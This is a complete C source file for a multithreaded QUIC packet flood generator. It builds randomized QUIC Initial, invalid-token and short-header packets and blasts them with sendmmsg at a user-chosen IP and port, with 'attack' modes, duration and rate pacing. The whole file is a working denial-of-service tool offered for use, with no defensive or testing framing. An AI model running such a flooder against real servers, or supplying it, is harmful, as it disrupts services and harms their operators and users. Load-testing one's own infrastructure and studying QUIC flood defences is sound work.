// SPDX-License-Identifier: GPL-2.0
/* High-rate sendmmsg QUIC flood generator with randomized headers/sizes/pacing. */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define BATCH 128
#define MAX_PKT_LEN 1450

enum atk_mode { ATK_INITIAL = 0, ATK_BAD_TOKEN = 1, ATK_SHORT = 2, ATK_MIXED = 3 };

struct worker_arg {
    struct sockaddr_in dst;
    enum atk_mode mode;
    int dur_sec;
    uint64_t target_pps;
    uint64_t pkts_sent;
    uint32_t seed;
};

static inline uint32_t xorshift32(uint32_t *s)
{
    uint32_t x = *s;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    *s = x;
    return x;
}

static size_t build_packet(uint8_t *p, enum atk_mode mode, uint32_t *seed)
{
    if (mode == ATK_MIXED) {
        uint32_t m = xorshift32(seed) % 3U;
        mode = (m == 0) ? ATK_INITIAL : (m == 1 ? ATK_BAD_TOKEN : ATK_SHORT);
    }

    uint32_t r0 = xorshift32(seed);
    uint32_t r1 = xorshift32(seed);

    if (mode == ATK_SHORT) {
        p[0] = (uint8_t)(0x40U | (r0 & 0x3fU));
        for (int k = 1; k < 21; k += 4) {
            uint32_t rv = xorshift32(seed);
            memcpy(p + k, &rv, 4);
        }
        return (size_t)(48U + (r1 % 1353U)); /* 48..1400 B */
    }

    p[0] = (uint8_t)(0xc0U | (r0 & 0x0fU));
    p[1] = 0x00;
    p[2] = 0x00;
    p[3] = 0x00;
    p[4] = 0x01; /* QUIC v1 */

    uint8_t dcid_len = (uint8_t)(4U + ((r0 >> 8) % 17U));  /* 4..20 */
    uint8_t scid_len = (uint8_t)((r0 >> 16) % 21U);        /* 0..20 */
    size_t pos = 5;
    p[pos++] = dcid_len;
    for (uint8_t i = 0; i < dcid_len; i++)
        p[pos++] = (uint8_t)(xorshift32(seed) & 0xffU);
    p[pos++] = scid_len;
    for (uint8_t i = 0; i < scid_len; i++)
        p[pos++] = (uint8_t)(xorshift32(seed) & 0xffU);

    if (mode == ATK_BAD_TOKEN) {
        uint8_t tok_len = (r1 & 1U) ? 37U : (uint8_t)(1U + ((r1 >> 1) % 63U));
        p[pos++] = tok_len;
        for (uint8_t i = 0; i < tok_len; i++)
            p[pos++] = (uint8_t)(xorshift32(seed) & 0xffU);
    } else {
        p[pos++] = 0; /* Token len = 0 */
    }

    size_t pkt_len = (size_t)(1200U + ((r1 >> 8) % 251U)); /* 1200..1450 B */
    if (pkt_len < pos + 4)
        pkt_len = pos + 4;
    return pkt_len;
}

static void *worker_fn(void *arg)
{
    struct worker_arg *w = arg;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0)
        return NULL;
    int sndbuf = 4 * 1024 * 1024;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    if (connect(fd, (const struct sockaddr *)&w->dst, sizeof(w->dst)) < 0) {
        close(fd);
        return NULL;
    }

    uint8_t bufs[BATCH][MAX_PKT_LEN];
    struct iovec iov[BATCH];
    struct mmsghdr msgs[BATCH];
    memset(bufs, 0, sizeof(bufs));
    memset(msgs, 0, sizeof(msgs));

    for (int i = 0; i < BATCH; i++) {
        iov[i].iov_base = bufs[i];
        iov[i].iov_len = build_packet(bufs[i], w->mode, &w->seed);
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    struct timespec t0, now;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        for (int i = 0; i < BATCH; i++)
            iov[i].iov_len = build_packet(bufs[i], w->mode, &w->seed);

        int n = sendmmsg(fd, msgs, BATCH, 0);
        if (n > 0)
            w->pkts_sent += (uint64_t)n;

        clock_gettime(CLOCK_MONOTONIC, &now);
        uint64_t elapsed_ns = (uint64_t)(now.tv_sec - t0.tv_sec) * 1000000000ULL +
                              (uint64_t)(now.tv_nsec - t0.tv_nsec);
        if (elapsed_ns >= (uint64_t)w->dur_sec * 1000000000ULL)
            break;

        if (w->target_pps > 0) {
            uint64_t expected_ns = (w->pkts_sent * 1000000000ULL) / w->target_pps;
            if (expected_ns > elapsed_ns + 50000ULL) {
                uint64_t wait_ns = expected_ns - elapsed_ns;
                struct timespec ts = {
                    .tv_sec = (time_t)(wait_ns / 1000000000ULL),
                    .tv_nsec = (long)(wait_ns % 1000000000ULL),
                };
                nanosleep(&ts, NULL);
            }
        }
    }

    close(fd);
    return NULL;
}

int main(int argc, char **argv)
{
    if (argc < 5) {
        fprintf(stderr,
                "Usage: %s <dst_ip> <port> <initial|bad-token|short|mixed> <dur_sec> [threads] [target_pps]\n",
                argv[0]);
        return 1;
    }

    enum atk_mode mode = ATK_INITIAL;
    if (strcmp(argv[3], "bad-token") == 0)
        mode = ATK_BAD_TOKEN;
    else if (strcmp(argv[3], "short") == 0)
        mode = ATK_SHORT;
    else if (strcmp(argv[3], "mixed") == 0)
        mode = ATK_MIXED;

    int dur = atoi(argv[4]);
    int nthr = argc >= 6 ? atoi(argv[5]) : 4;
    if (nthr < 1) nthr = 1;
    if (nthr > 64) nthr = 64;
    uint64_t total_pps = argc >= 7 ? strtoull(argv[6], NULL, 10) : 0;
    uint64_t per_thr_pps = total_pps > 0 ? (total_pps / (uint64_t)nthr) : 0;
    if (total_pps > 0 && per_thr_pps == 0)
        per_thr_pps = 1;

    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)atoi(argv[2])),
    };
    inet_pton(AF_INET, argv[1], &dst.sin_addr);

    pthread_t th[64];
    struct worker_arg args[64];
    for (int i = 0; i < nthr; i++) {
        args[i].dst = dst;
        args[i].mode = mode;
        args[i].dur_sec = dur;
        args[i].target_pps = per_thr_pps;
        args[i].pkts_sent = 0;
        args[i].seed = 0x12345678U ^ ((uint32_t)i * 0x9e3779b9U);
        pthread_create(&th[i], NULL, worker_fn, &args[i]);
    }

    uint64_t tot = 0;
    for (int i = 0; i < nthr; i++) {
        pthread_join(th[i], NULL);
        tot += args[i].pkts_sent;
    }
    printf("pkts=%llu pps=%.0f\n", (unsigned long long)tot, dur > 0 ? (double)tot / dur : 0.0);
    return 0;
}
